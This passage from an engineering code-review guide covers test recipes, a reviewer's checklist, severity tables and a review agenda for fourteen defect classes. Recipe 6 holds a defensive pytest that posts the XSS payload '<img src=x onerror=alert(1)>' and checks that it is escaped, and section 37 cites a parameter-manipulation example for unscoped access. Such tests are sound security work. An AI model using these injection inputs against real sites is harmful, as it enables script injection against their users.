Shape: force the failure, assert the completion marker stayed unset and the failure was recorded. The mirror-image test for the UI: mocked 500, assert the row is still present and the toast rendered.

**Recipe 5: timezone-pinned boundary test (F-06).**

```python
@pytest.mark.parametrize("tz", ["America/New_York", "Asia/Kolkata"])
def test_trial_runs_to_local_end_of_day(tz, account_in_tz):
    freeze_utc("2024-03-10T03:30:00Z")  # 22:30 Mar 9 in New York
    assert is_trial_over(account_in_tz) is False
```

Shape: pin the zone, freeze an instant chosen to straddle midnight in that zone, assert the product decision the pricing page claims. One DST-transition date in the parameter list catches offset hardcoding.

**Recipe 6: payload and cache-isolation contract tests (F-07, F-14).**

```python
def test_comment_renders_payload_escaped(client, commenter, post):
    commenter.post(body="<img src=x onerror=alert(1)>")
    html = client.get(f"/posts/{post.id}").text
    assert "<img src=x" not in html and "&lt;img" in html

def test_usage_report_is_tenant_scoped(org_a_client, org_b_client):
    a = org_a_client.get("/api/v2/usage-report?month=2024-01").json()
    b = org_b_client.get("/api/v2/usage-report?month=2024-01").json()
    assert a["org_id"] == ORG_A and b["org_id"] == ORG_B
```

Shape: the payload test asserts the encoding actually applied, not just a 200. The isolation test runs two authenticated clients through the same request and asserts the payloads differ by tenant.

**Recipe 7: deterministic timing test (F-09).**

```javascript
it("retries exactly twice with the configured backoff", async () => {
  vi.useFakeTimers();
  const promise = deliver("https://hooks.test/eg");
  await vi.advanceTimersByTimeAsync(2000);
  expect(attempts()).toBe(3);
  expect(gapBetween(attempts()[0], attempts()[1])).toBe(500);
  await promise;
});
```

Shape: fake the clock, advance it explicitly, assert the schedule. No sleeps, no runner dependence, no suite-time cost.

Each recipe is one afternoon to adapt and lands permanently. The conversion is the difference between a review thread (fix once) and a guard (fix forever); the good author replies above are the moment-to-moment version of the same move.

## 34. The reviewer's ten-line scan, derived from the fourteen

A compressed desk check to run on any small diff before posting findings. Each line is a question; each question maps to an entry.

```text
1. Who can reach the new surface, and is that enforced server-side?   (F-01)
2. Does every loop's dot-access have an eager load behind it?         (F-02)
3. Is every list the diff returns bounded by cap and cursor?          (F-03)
4. Does every catch still let the completion state tell the truth?    (F-04)
5. Does every optimistic update roll back when the request fails?     (F-05)
6. Does every date comparison name its clock and timezone?            (F-06)
7. Is any escape filter bypassed without a sanitizer in the pipeline? (F-07)
8. Does every new dependency line carry a pin and a lockfile diff?    (F-08)
9. Does every sleep in a test stand in for an awaitable observable?   (F-09)
10. Is every schema change's rollback rehearsed or declared one-way?  (F-10)
11. Does every destructive default ship OFF with an owned flip?       (F-11)
12. Do error bodies carry a request id and nothing else?              (F-12)
13. Does every input carry a real label, not only a placeholder?      (F-13)
14. Does every cache key carry the tenant and validated params?       (F-14)
```

Fourteen lines cover the library; the reviewer who answers them has run the catalog's security, performance, accessibility, correctness, and test groups at working depth. The scan does not replace the workflow -- it is the fast pass that decides where the long looks go.

## 35. Cross-index to the FAQ

Each finding has process questions around it that the entry cannot answer. The FAQ entry is named here; the pairing goes both ways -- FAQ readers are sent back to the worked example.

| Finding | The process question | FAQ entry |
| --- | --- | --- |
| F-01 | What is the minimum security pass for every PR? | Q-27 |
| F-01 | How do I review authorization beyond login? | Q-28 |
| F-02 | How do I estimate query count in review? | Q-36 |
| F-02 | When is an N+1 acceptable? | Q-37 |
| F-03 | When does performance belong in a ticket? | Q-42 |
| F-04 | When is an empty catch acceptable? | Q-23 |
| F-04 | How do I review tests for failure paths? | Q-51 |
| F-05 | How do I review client state changes? | Q-13 |
| F-06 | How do I review boundary logic? | Q-22 |
| F-07 | How do I review input validation without nitpicking? | Q-29 |
| F-08 | How do I review dependencies in five minutes? | Q-33 |
| F-09 | When do sleep-based tests get flagged? | Q-52 |
| F-10 | How do I review a schema change? | Q-15 |
| F-11 | What does an approval commit me to? | Q-67 |
| F-12 | What makes an error message a leak? | Q-32 |
| F-13 | How do I catch a missing label in a diff? | Q-44 |
| F-14 | How do I review caching changes? | Q-39 |
| All | The author disagrees with my BLOCK -- now what? | Q-75 |
| All | How do I review a huge PR that arrived anyway? | Q-76 |
| All | How do I review AI-generated code? | Q-77 |
| All | How do I review an urgent hotfix? | Q-78 |

## 36. Maintenance notes

- The fourteen entries are fictional composites: the defect shapes are drawn from recurring review patterns, but no entry describes a specific real repository, and names, numbers, and measurements are illustrative. When adapting a recipe, re-derive the measurement on your own data.
- IDs in this file (F-01 to F-14, F-201 in the case study) are stable for citation from other threads and files. New entries take F-15 onward; the composite PR findings use the F-2xx space to avoid collision.
- Rule references follow the catalog's group map and are checked against `../rules/review-rule-catalog.md` when the catalog changes. If the catalog renumbers, update the citations in the same change that renumbers it -- the citation is only as good as its currency.
- The relative links in every "Where to read more" section resolve from this file's directory (`examples/`). Moves of any referenced file must sweep these sections; the link check is part of the entry acceptance checklist in section 25.
- This file's TOC is regenerated on edit; keep section headings in the pattern "N. Title" so anchors stay stable for the cross-references from the FAQ and the main skill page.

## 37. Second-order effects: the findings behind the findings

Each of the fourteen has a shadow: the defect that shows up later because of how the first one was fixed, ignored, or guarded. Reviewers who know the shadows catch the sequel before it ships.

**After F-01: the scoped-but-leaky list.** Fix the detail endpoint and the family sweep finds the siblings -- but the third sibling is usually a search or export endpoint whose filters compose into unscoped access (`status=any&org=all` for admins, reachable by non-admins via parameter manipulation). The shadow is filter composition: each parameter scoped alone, none scoped together. Guard: a matrix test over filter combinations, not just single parameters.

**After F-02: the eager load that overshoots.** Restore `select_related` and six months later the list query drags a dozen joined tables nobody renders, because the fix became a habit. The shadow is over-fetching as folklore. Guard: revisit the join set whenever the page's columns change; the query-count assertion pins the count, and the review question becomes "does two still mean two?"

**After F-03: the cap that becomes a limit.** Add the 200-row cap and clients start assuming 200 rows is the whole dataset. The shadow is a silent contract -- `truncated: true` was in the fix, and the next PR that drops the flag is the finding. Guard: the cursor contract test asserts the flag exists and flips when the cap binds.

**After F-04: the retry storm.** Restore propagation and the queue retries a permanently failing partner forever, at whatever interval the backoff allows. The shadow is the flip side of silent loss: loud, unbounded repetition. Guard: a max-attempts ceiling with a dead-letter path, and the per-hook status metric from the original fix -- the two fixes are a pair, not alternatives.

**After F-05: the toast that becomes the error UX.** Add rollback plus toast and every failure on the page gets a toast, including ones the user must act on by navigation. The shadow is error UX by accretion. Guard: one review question -- "does every failure on this page have a recovery action within one click?" -- beats three new toast variants.

**After F-06: the boundary that moves.** Store end-of-day at signup and the shadow is the customer who crosses timezones: their trial ends at the signup city's midnight, which is not where they live now. Guard: the product decision documented as "billing timezone is fixed at signup" or "follows current profile tz" -- either is defensible, silence is not.

**After F-07: the sanitizer that ages.** Ship the allowlist and the shadow is entropy: new tags get added to the allowlist per feature request until it is an unsanitized passthrough again. Guard: the allowlist lives in one reviewed constant with a test that fails if it grows; changes are PRs, not patches.

**After F-08: the pin that rots.** Pin exactly and the shadow is a year of unapplied security patches, discovered during an incident instead of a renovate PR. Guard: automated bump PRs on a schedule (the reply in F-08 names this); the pin's job is determinism, tooling's job is freshness -- one without the other is the sequel.

**After F-09: the fake-timer monoculture.** Convert the suite to fake timers and the shadow is integration tests that never exercise a real scheduler, plus debounce bugs that only production's real clocks find. Guard: one focused real-timer test per timing contract (the reply in F-09 already kept it); the monoculture is visible when "advanceTimersByTime" appears in integration tests.

**After F-10: the rehearsed rollback that goes stale.** Rehearse the downgrade and the shadow is drift: three schema changes later, the documented rollback restores a schema the current code cannot run. Guard: the runbook lists the rollback's tested-against revision; re-rehearse on the release checklist whenever migrations land.

**After F-11: the flag graveyard.** Default-off, staged enable, and two years later the code has nine flags nobody remembers enabling, each a permanent branch in behavior. Guard: the flag registry with an owner and a removal date per flag; the review question for every new flag is "what removes it?"

**After F-12: the request id that goes unread.** Ship the id and support never wires the lookup view, so the disclosure is fixed and the original support pain persists -- and six months later someone re-adds `str(e)` "because support needs it". Guard: the support playbook ships in the same PR as the fix; the lint test asserting no detail keys makes the re-addition fail CI, which is how the loop stays closed.

**After F-13: the sr-only habit.** Add visually hidden labels and the shadow is forms where everything passes axe and nothing is visible -- labels exist, context does not. Guard: the keyboard-only pass and one sighted-user check remain part of the a11y routine; automation catches names, humans catch meaning.

**After F-14: the key that over-partitions.** Add org (and per-user, and locale) to keys and the shadow is a cache hit rate in the floor, plus the stampede on cold keys. Guard: hit-rate metrics per cache namespace and the per-key lock from F-14's edge cases -- partitioning correctness and partitioning cost are reviewed together, always.

The pattern across all fourteen shadows: the fix that removes a defect also removes a constraint the defect was accidentally providing (a bound, a signal, a ceiling), and the sequel lives in what the constraint was doing. The review question that catches all of them is the same: "what did this defect's presence, and this fix's absence, each take responsibility for?"

## 38. Quick answer key for the drills

For self-testing: the one-line verdicts for section 19's seven drills, with the deciding test in parentheses. Read the drill, decide, then compare.

- Drill 1 (mesh stripping tenant headers): WARN with the compensating control documented as an ADR; BLOCK if the mesh rule cannot be produced. (Merge test with evidence.)
- Drill 2 (cap raised in the same PR as the eager load dropped): BLOCK on a hot path, or WARN with an immediate dated ticket if the endpoint is demonstrably cold. (Signature test at 200 rows.)
- Drill 3 (best-effort analytics ping swallowed): NOTE or low WARN; rename the log, add a counter. (Contract-first reading; action test.)
- Drill 4 (single-country product, TZ pinned by manifest and tests): WARN at most, fix still one-clock; BLOCK only while the pin is folklore. (Merge test against the artifact.)
- Drill 5 (XSS in an internal admin tool): BLOCK unchanged. (Signature test; the boundary erodes first.)
- Drill 6 (greenfield migration, empty table, real downgrade): no finding; a NOTE only if repo convention demands the shape. (The reason behind the rule is absent.)
- Drill 7 (SSO-gated admin SPA, error bodies with stacks): WARN, request-id fix, disposition recorded. (Internal dial: one notch, never to NOTE.)

Seven drills, seven different outcomes from seven nearly identical-looking shapes. That spread is the argument for running the tests instead of memorizing labels -- and for writing the deciding sentence into the thread, so the next reviewer inherits the reasoning and not just the verdict.

## 39. Decision table: evidence variants and their labels

The drills showed severity moving with evidence. This table generalizes: for each finding family, how the label shifts across the evidence states a thread actually encounters. Keep it beside the assignment tests, not instead of them.

| Family | Clear evidence for the defect | Compensating control produced | Bound or contract named | No evidence either way |
| --- | --- | --- | --- | --- |
| Authorization gaps (F-01, F-14) | BLOCK | WARN + ADR naming the boundary | BLOCK (bounds do not apply to isolation) | BLOCK (default when thin) |
| Query-shape regressions (F-02) | WARN with measurement | NOTE (shape already compensated) | WARN capped; BLOCK uncapped or hot | WARN pending measurement |
| Unbounded contracts (F-03) | WARN growing by projection | NOTE with the cap documented | WARN; BLOCK if client renders all rows | WARN pending growth data |
| Failure-path erosion (F-04) | BLOCK on trusted state | BLOCK unless the contract is written best-effort | NOTE/WARN for genuinely best-effort | BLOCK (default when thin) |
| Client/server splits (F-05) | WARN; BLOCK on irreversible follow-ups | NOTE if server is authoritative and refresh is cheap | WARN with the reload caveat | WARN pending reload behavior |
| Clock comparisons (F-06) | BLOCK | WARN with pinned, versioned, tested environment | WARN with stored boundaries | BLOCK (ambient dependence) |
| Encoding bypasses (F-07) | BLOCK | BLOCK; controls are layers, not replacements | BLOCK (trust never bounds injection) | BLOCK (default when thin) |
| Dependency drift (F-08) | WARN | NOTE with lockfile and scan wired | WARN for libraries with declared ranges | WARN pending lockfile check |
| Timing-dependent tests (F-09) | WARN | NOTE if observables already asserted elsewhere | WARN; BLOCK once the suite is flaky | WARN pending suite history |
| Rollback paths (F-10) | WARN with runbook gap named | NOTE for greenfield or declared one-way | WARN; BLOCK if upgrade destroys data | WARN pending runbook read |
| Destructive defaults (F-11) | BLOCK | WARN only with owned, written enablement gate | BLOCK (irreversibility is not bounded) | BLOCK (default when thin) |
| Disclosure channels (F-12) | WARN; BLOCK unauthenticated at scale | NOTE/WARN for staff-only surfaces with RBAC views | WARN with the request-id pattern | WARN pending surface audit |
| Accessible names (F-13) | BLOCK | BLOCK (no control compensates a missing name) | BLOCK (the control either has a name or does not) | BLOCK (default when thin) |
| Cache identities (F-14) | BLOCK | WARN only with tenant-scoped evidence at every layer | BLOCK for cross-tenant payloads | BLOCK (default when thin) |

Reading the table: columns are evidence states, cells are labels with the deciding test named in the drills. Two rows -- encoding bypasses and accessible names -- never soften, because no compensating control restores what they remove: a sanitized pipeline and a named control. Two families -- authorization and cache identity -- share a row shape because they are the same defect at different layers; the cache row's WARN cell is deliberately the loneliest in the table, earned only by tenant-scoped evidence at every layer of a multi-level cache.

The table's honest use is as a checklist against overconfidence: when your instinct disagrees with a cell, the drills are the place to re-run the reasoning. When the thread's evidence matches a cell, write the label and one sentence of why -- the table carries the pattern, the sentence carries the case.

## 40. Where the library ends

Fourteen findings cannot carry a skill; they can carry its format. Everything downstream of format -- the laws that explain why the format works, the catalog that checks it, the FAQ that handles the threads it produces, the scenario files that pair it with the user's side -- is linked from every entry's last lines, and the main skill page ties the whole stack together.

What this file does not contain, on purpose: rule texts (the catalog owns them), law arguments (the laws own them), UX laws and states (the scenario volumes own them), process answers (the FAQ owns them), and prompt banks (the critique library owns them). Where an entry needed one of those, it linked; duplication would fork authority, and forked authority is how reference material rots.

If you take one habit from the file, take the closing sentence of every entry: read the rule, not just the number. The number routes you; the rule decides. The fourteen entries are the shape; the catalog is the law of the shape; and the next diff in front of you is the only one that matters right now.

## 41. One-page review agenda built from the library

Everything above, compressed onto one page a reviewer can keep beside the diff. The agenda assumes a small PR and about forty minutes; it scales down by dropping stages and saying which were skipped.

**Before the diff (five minutes).**

1. Read the requirement and the description; state the outcome in one sentence.
2. Read the diff's shape: files touched, lines added and removed, what got deleted.
3. Pick the two entries from section 22's table that match the risk; read them.

**The long looks (twenty minutes).**

4. Trace the happy path end to end, then one failure path per new or changed branch (F-04's lesson: check what the tail does when the middle fails).
5. Ask the ten-line scan's security questions: who can reach it, what can it return, what does it leak (F-01, F-03, F-12, F-14).
6. Ask the performance question: what multiplies here -- rows, tenants, days, requests (F-02, F-03, F-14).
7. Ask the clock question: which calendar does each comparison use (F-06).
8. Ask the client question: what does the screen claim while the server disagrees (F-05).
9. Ask the name question: does every control the diff touches have a real label (F-13).

**The change's own claims (ten minutes).**

10. Tests: do they pin the behavior and the failure mode, or the fixture (F-09; section 28)?
11. Manifests and migrations: pins, locks, rollbacks, rehearsed or declared (F-08, F-10).
12. Flags and defaults: what starts running at merge, and who owns the flip (F-11).
13. Contracts stated in the description: named, or a finding waiting to happen (section 30).

**The thread (five minutes).**

14. Post findings in severity order, contract format, one defect per ID; companions get the Nit framing.
15. Offer the sweep when the defect generalizes; offer the call when the thread is positional.
16. Close with what you reviewed, what you skipped, and what would change your mind.

The agenda's arithmetic is deliberate: half the time on the change's own claims and the long looks, ten minutes on what the diff asserts about itself, five on writing. Reviews that invert that split -- minutes on the diff, an essay in the thread -- produce the anti-examples in section 24; reviews that run this order produce the replies in sections 3 through 16.

**A closing note on using the agenda.** It is a floor, not a ceiling: specialist changes (schema, auth, billing) add their specialist passes from the catalog's groups, and the workflow in `../../collestro-review.md` remains the authoritative sequence. What the agenda adds is the library's own memory -- fourteen defect classes, one scan, one format -- arranged so that a reviewer's first read is already the second read the defects were hoping to avoid.

## 42. How to cite this library in a live thread

Citation is how the library compounds: each live thread that names an entry teaches the next reader where the patterns live. Three citation forms, from cheapest to richest.

**The shorthand, for threads where the reviewer and author share the vocabulary:**

```text
Same shape as F-04 -- the catch also erases deliveredAt. Details
follow the contract block below.
```

**The pointer, when the author may not know the file:**

```text
This is the cache-identity defect class -- worked example:
examples/review-findings-library.md, entry F-14 (two-tenant
test included there). Your key needs the org id and a
validated range; the fix block below is adapted to this
endpoint.
```

**The precedent, when severity is contested:**

```text
On the BLOCK/WARN question: see the severity section of entry
F-14 for why cache isolation does not soften, and section 39's
decision table row for cache identities. If you believe a
compensating control exists at every cache layer here, that is
exactly the evidence the drill asks for -- produce it and the
label moves.
```

Rules of citation that keep the mechanism honest:

- Cite the entry for the pattern and the reasoning; the finding in the thread carries its own ID, evidence, and location. A citation never substitutes for the contract block -- "see F-04" without a Where and Why is the anti-example in section 24 wearing a library card.
- Cite the section, not the whole file, when the point is narrow (section 39's table row, section 19's drill). Whole-file citations are how references become decorations.
- When a live thread teaches something the library lacks -- a new defect class, a rebuttal no entry answers, a guard the recipes miss -- that is the next entry. The acceptance checklist in section 25 applies from draft one.
- When an entry's guidance conflicts with the catalog or the laws, the catalog and laws win, and the entry gets corrected in the same change. The citation chain only works while the library stays subordinate to the standards it points at.

A team that cites its library in its threads gets a second benefit the file cannot ship by itself: severity calibration converges. The shorthand assumes shared vocabulary; six months of citation builds it -- and that shared vocabulary is the cheapest review-quality infrastructure a team can buy, because it costs nothing but the discipline of pointing.
